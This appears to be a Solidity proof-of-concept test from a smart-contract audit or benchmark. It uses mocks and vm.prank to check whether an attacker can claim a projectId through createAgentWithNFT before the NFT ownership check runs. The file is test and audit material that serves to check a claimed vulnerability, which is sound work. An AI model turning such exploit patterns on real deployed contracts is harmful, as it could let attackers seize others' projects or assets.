// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_334_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        nft.mint(victim, 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithNFT(pid, "proposal", address(0), "https://example.com", 1) {
            ok = true;
        } catch {
            ok = false;
        }

        // If the ownership check runs before setProjectId, this reverts and ok == false.
        // The test fails, showing the ordering assumption in the claim does not hold.
        assertTrue(ok, "attacker could not claim projectId before NFT ownership check");
    }
}
